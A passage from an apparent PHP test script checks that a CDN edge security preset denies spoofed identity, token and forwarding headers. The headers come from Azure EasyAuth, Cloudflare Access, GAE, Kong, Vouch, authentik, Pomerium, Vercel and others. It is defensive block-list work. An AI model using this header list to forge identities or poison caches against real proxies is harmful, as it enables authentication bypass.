	'secpreset_cdn_poison_xappengineuserid_v1' => 'X-Appengine-User-Id',
	'secpreset_cdn_poison_xappenginecron_v1' => 'X-Appengine-Cron',
	'secpreset_cdn_poison_xappenginequeue_v1' => 'X-Appengine-QueueName',
);
$round135CdnPoisonOk = true;
foreach ($round135CdnPoison as $cname => $hname) {
	if (!isset($edgeChains[$cname]) || $edgeChains[$cname]['table'] !== '!sec_cdn_edge'
		|| $edgeChains[$cname]['arr']['action'] !== 'deny'
		|| !isset($edgeChains[$cname]['models']['acl_header'])
		|| $edgeChains[$cname]['models']['acl_header']['header'] !== $hname) {
		$round135CdnPoisonOk = false;
	}
}
ext_check('CDN 边缘新增 IIS ARR/Cloudflare Access/GAE 身份与证书头拦截链', $round135CdnPoisonOk);

$cname = 'secpreset_cdn_poison_xazureclientip_v1';
$hname = 'X-Azure-ClientIP';
ext_check('CDN 边缘新增 X-Azure-ClientIP 合法性校验',
	isset($edgeChains[$cname])
	&& $edgeChains[$cname]['arr']['action'] === 'deny'
	&& isset($edgeChains[$cname]['models']['acl_header#present'], $edgeChains[$cname]['models']['acl_header#allow'])
	&& $edgeChains[$cname]['models']['acl_header#present']['header'] === $hname
	&& $edgeChains[$cname]['models']['acl_header#allow']['header'] === $hname
	&& strpos($edgeChains[$cname]['models']['acl_header#allow']['val'], '^') === 0
	&& strpos($edgeChains[$cname]['models']['acl_header#allow']['val'], '[[:space:]]*') !== false);
ext_check('安全页文案同步 IIS ARR/Cloudflare Access/GAE 与 X-Azure-ClientIP',
	strpos($tpl, 'X-ARR-ClientCert/X-ARR-ClientCertChain') !== false
	&& strpos($tpl, 'Cf-Access-Authenticated-User-Email/Cf-Access-Authenticated-User-Id/Cf-Access-Jwt-Assertion') !== false
	&& strpos($tpl, 'X-Appengine-User-Email/X-Appengine-User-Id/X-Appengine-Cron/X-Appengine-QueueName') !== false
	&& strpos($tpl, 'X-Cluster-Client-IP/X-Azure-ClientIP') !== false);

$round136CdnPoison = array(
	'secpreset_cdn_poison_xmsprincipalidp_v1' => 'X-MS-CLIENT-PRINCIPAL-IDP',
	'secpreset_cdn_poison_xmsprincipalauthtyp_v1' => 'X-MS-CLIENT-PRINCIPAL-AUTH-TYP',
	'secpreset_cdn_poison_xmsprincipalauthclass_v1' => 'X-MS-CLIENT-PRINCIPAL-AUTH-CLASS',
	'secpreset_cdn_poison_xmsprincipalclaims_v1' => 'X-MS-CLIENT-PRINCIPAL-CLAIMS',
);
$round136CdnPoisonOk = true;
foreach ($round136CdnPoison as $cname => $hname) {
	if (!isset($edgeChains[$cname]) || $edgeChains[$cname]['table'] !== '!sec_cdn_edge'
		|| $edgeChains[$cname]['arr']['action'] !== 'deny'
		|| !isset($edgeChains[$cname]['models']['acl_header'])
		|| $edgeChains[$cname]['models']['acl_header']['header'] !== $hname) {
		$round136CdnPoisonOk = false;
	}
}
ext_check('CDN 边缘新增 Azure EasyAuth 其余身份头拦截链', $round136CdnPoisonOk);

$round136CdnIp = array(
	'secpreset_cdn_poison_xenvoyexternaladdr_v1' => 'X-Envoy-External-Address',
	'secpreset_cdn_poison_cfconnectingipv6_v1' => 'CF-Connecting-IPv6',
);
$round136CdnIpOk = true;
foreach ($round136CdnIp as $cname => $hname) {
	if (!isset($edgeChains[$cname])
		|| !isset($edgeChains[$cname]['models']['acl_header#present'], $edgeChains[$cname]['models']['acl_header#allow'])
		|| $edgeChains[$cname]['models']['acl_header#allow']['header'] !== $hname
		|| strpos($edgeChains[$cname]['models']['acl_header#allow']['val'], '^') !== 0) {
		$round136CdnIpOk = false;
	}
}
ext_check('CDN 边缘校验 Envoy/Cloudflare IPv6 来源 IP 头', $round136CdnIpOk);
ext_check('安全页文案同步 Azure EasyAuth 与 Envoy/CF IPv6 来源头',
	strpos($tpl, 'X-MS-CLIENT-PRINCIPAL-IDP/X-MS-CLIENT-PRINCIPAL-AUTH-TYP/X-MS-CLIENT-PRINCIPAL-AUTH-CLASS/X-MS-CLIENT-PRINCIPAL-CLAIMS') !== false
	&& strpos($tpl, 'X-Azure-ClientIP/X-Envoy-External-Address/CF-Connecting-IPv6') !== false);

$round137CdnPoison = array(
	'secpreset_cdn_poison_xconsumerusername_v1' => 'X-Consumer-Username',
	'secpreset_cdn_poison_xconsumerid_v1' => 'X-Consumer-ID',
	'secpreset_cdn_poison_xconsumercustomid_v1' => 'X-Consumer-Custom-ID',
	'secpreset_cdn_poison_xcredentialusername_v1' => 'X-Credential-Username',
	'secpreset_cdn_poison_xcredentialidentifier_v1' => 'X-Credential-Identifier',
	'secpreset_cdn_poison_xanonymousconsumer_v1' => 'X-Anonymous-Consumer',
);
$round137CdnPoisonOk = true;
foreach ($round137CdnPoison as $cname => $hname) {
	if (!isset($edgeChains[$cname]) || $edgeChains[$cname]['table'] !== '!sec_cdn_edge'
		|| $edgeChains[$cname]['arr']['action'] !== 'deny'
		|| !isset($edgeChains[$cname]['models']['acl_header'])
		|| $edgeChains[$cname]['models']['acl_header']['header'] !== $hname) {
		$round137CdnPoisonOk = false;
	}
}
ext_check('CDN 边缘新增 Kong 网关消费者身份头拦截链', $round137CdnPoisonOk);
ext_check('安全页文案同步 Kong 网关消费者身份头',
	strpos($tpl, 'X-Consumer-Username/X-Consumer-ID/X-Consumer-Custom-ID') !== false
	&& strpos($tpl, 'X-Credential-Username/X-Credential-Identifier/X-Anonymous-Consumer') !== false);

$round138CdnPoison = array(
	'secpreset_cdn_poison_xmstokenaadaccess_v1' => 'X-MS-TOKEN-AAD-ACCESS-TOKEN',
	'secpreset_cdn_poison_xmstokenaadid_v1' => 'X-MS-TOKEN-AAD-ID-TOKEN',
	'secpreset_cdn_poison_xmstokenaadrefresh_v1' => 'X-MS-TOKEN-AAD-REFRESH-TOKEN',
	'secpreset_cdn_poison_xmstokenaadexpires_v1' => 'X-MS-TOKEN-AAD-EXPIRES-ON',
	'secpreset_cdn_poison_xvouchuser_v1' => 'X-Vouch-User',
	'secpreset_cdn_poison_xvouchemail_v1' => 'X-Vouch-IdP-Email',
	'secpreset_cdn_poison_xvouchgroups_v1' => 'X-Vouch-IdP-Groups',
	'secpreset_cdn_poison_xvouchaccess_v1' => 'X-Vouch-IdP-AccessToken',
	'secpreset_cdn_poison_xvouchid_v1' => 'X-Vouch-IdP-IdToken',
);
$round138CdnPoisonOk = true;
foreach ($round138CdnPoison as $cname => $hname) {
	if (!isset($edgeChains[$cname]) || $edgeChains[$cname]['table'] !== '!sec_cdn_edge'
		|| $edgeChains[$cname]['arr']['action'] !== 'deny'
		|| !isset($edgeChains[$cname]['models']['acl_header'])
		|| $edgeChains[$cname]['models']['acl_header']['header'] !== $hname) {
		$round138CdnPoisonOk = false;
	}
}
ext_check('CDN 边缘新增 Azure EasyAuth 令牌存储头与 Vouch Proxy 身份头拦截链', $round138CdnPoisonOk);
ext_check('安全页文案同步 Azure 令牌存储头与 Vouch Proxy 身份头',
	strpos($tpl, 'X-MS-TOKEN-AAD-ACCESS-TOKEN/X-MS-TOKEN-AAD-ID-TOKEN') !== false
	&& strpos($tpl, 'X-Vouch-User/X-Vouch-IdP-Email/X-Vouch-IdP-Groups') !== false
	&& strpos($tpl, 'X-Vouch-IdP-AccessToken/X-Vouch-IdP-IdToken') !== false);

$round139CdnPoison = array(
	'secpreset_cdn_poison_xmstokenfacebookaccess_v1' => 'X-MS-TOKEN-FACEBOOK-ACCESS-TOKEN',
	'secpreset_cdn_poison_xmstokengoogleaccess_v1' => 'X-MS-TOKEN-GOOGLE-ACCESS-TOKEN',
	'secpreset_cdn_poison_xmstokentwitteraccess_v1' => 'X-MS-TOKEN-TWITTER-ACCESS-TOKEN',
	'secpreset_cdn_poison_xmstokentwittersecret_v1' => 'X-MS-TOKEN-TWITTER-ACCESS-TOKEN-SECRET',
	'secpreset_cdn_poison_xmstokenmsaaccess_v1' => 'X-MS-TOKEN-MICROSOFTACCOUNT-ACCESS-TOKEN',
	'secpreset_cdn_poison_xmstokenmsarefresh_v1' => 'X-MS-TOKEN-MICROSOFTACCOUNT-REFRESH-TOKEN',
	'secpreset_cdn_poison_xauthentikusername_v1' => 'X-Authentik-Username',
	'secpreset_cdn_poison_xauthentikemail_v1' => 'X-Authentik-Email',
	'secpreset_cdn_poison_xauthentikgroups_v1' => 'X-Authentik-Groups',
	'secpreset_cdn_poison_xauthentikuid_v1' => 'X-Authentik-Uid',
	'secpreset_cdn_poison_xauthentikjwt_v1' => 'X-Authentik-Jwt',
	'secpreset_cdn_poison_xauthentikname_v1' => 'X-Authentik-Name',
	'secpreset_cdn_poison_xpomeriumemail_v1' => 'X-Pomerium-Authenticated-User-Email',
	'secpreset_cdn_poison_xpomeriumgroups_v1' => 'X-Pomerium-Authenticated-User-Groups',
	'secpreset_cdn_poison_xpomeriumid_v1' => 'X-Pomerium-Authenticated-User-Id',
	'secpreset_cdn_poison_xpomeriumjwt_v1' => 'X-Pomerium-Jwt-Assertion',
);
$round139CdnPoisonOk = true;
foreach ($round139CdnPoison as $cname => $hname) {
	if (!isset($edgeChains[$cname]) || $edgeChains[$cname]['table'] !== '!sec_cdn_edge'
		|| $edgeChains[$cname]['arr']['action'] !== 'deny'
		|| !isset($edgeChains[$cname]['models']['acl_header'])
		|| $edgeChains[$cname]['models']['acl_header']['header'] !== $hname) {
		$round139CdnPoisonOk = false;
	}
}
ext_check('CDN 边缘新增 Azure 其它 IdP 令牌与 authentik/Pomerium 代理身份头拦截链', $round139CdnPoisonOk);

$round140CdnPoison = array(
	'secpreset_cdn_poison_xaccelredirect_v1' => 'X-Accel-Redirect',
	'secpreset_cdn_poison_xsendfile_v1' => 'X-Sendfile',
	'secpreset_cdn_poison_xlighttpdscheme_v1' => 'X-Lighttpd-Scheme',
	'secpreset_cdn_poison_xvercelforwarded_v1' => 'X-Vercel-Forwarded-For',
	'secpreset_cdn_poison_xvercelproxied_v1' => 'X-Vercel-Proxied-For',
	'secpreset_cdn_poison_xfwdfororiginal_v1' => 'X-Forwarded-For-Original',
	'secpreset_cdn_poison_xfwdproxy_v1' => 'X-Forwarded-Proxy',
	'secpreset_cdn_poison_xfwdby_v1' => 'X-Forwarded-By',
	'secpreset_cdn_poison_xfwdip_v1' => 'X-Forwarded-IP',
	'secpreset_cdn_poison_xfwdscriptname_v1' => 'X-Forwarded-Script-Name',
	'secpreset_cdn_poison_xfwdservername_v1' => 'X-Forwarded-Server-Name',
	'secpreset_cdn_poison_xistioattrs_v1' => 'X-Istio-Attributes',
);
$round140CdnPoisonOk = true;
foreach ($round140CdnPoison as $cname => $hname) {
	if (!isset($edgeChains[$cname]) || $edgeChains[$cname]['table'] !== '!sec_cdn_edge'
		|| $edgeChains[$cname]['arr']['action'] !== 'deny'
		|| !isset($edgeChains[$cname]['models']['acl_header'])
		|| $edgeChains[$cname]['models']['acl_header']['header'] !== $hname
		|| $edgeChains[$cname]['models']['acl_header']['val'] !== '.*') {
		$round140CdnPoisonOk = false;
	}
}
ext_check('CDN 边缘新增内部重定向/发送文件与 Vercel/转发来源伪造头拦截链', $round140CdnPoisonOk);
ext_check('安全页文案同步内部重定向头与 Vercel/Istio 转发头',
	strpos($tpl, 'X-Accel-Redirect/X-Sendfile/X-Lighttpd-Scheme') !== false
	&& strpos($tpl, 'X-Vercel-Forwarded-For/X-Vercel-Proxied-For') !== false);
ext_check('安全页文案同步 Azure 其它 IdP 令牌与 authentik/Pomerium 身份头',
	strpos($tpl, 'X-MS-TOKEN-FACEBOOK-ACCESS-TOKEN') !== false
	&& strpos($tpl, 'X-Authentik-Username/X-Authentik-Email/X-Authentik-Groups') !== false
	&& strpos($tpl, 'X-Pomerium-Authenticated-User-Email') !== false);

printf("\nPHP security_preset_ext_test: PASS=%d FAIL=%d\n", $pass, $fail);
exit($fail === 0 ? 0 : 1);
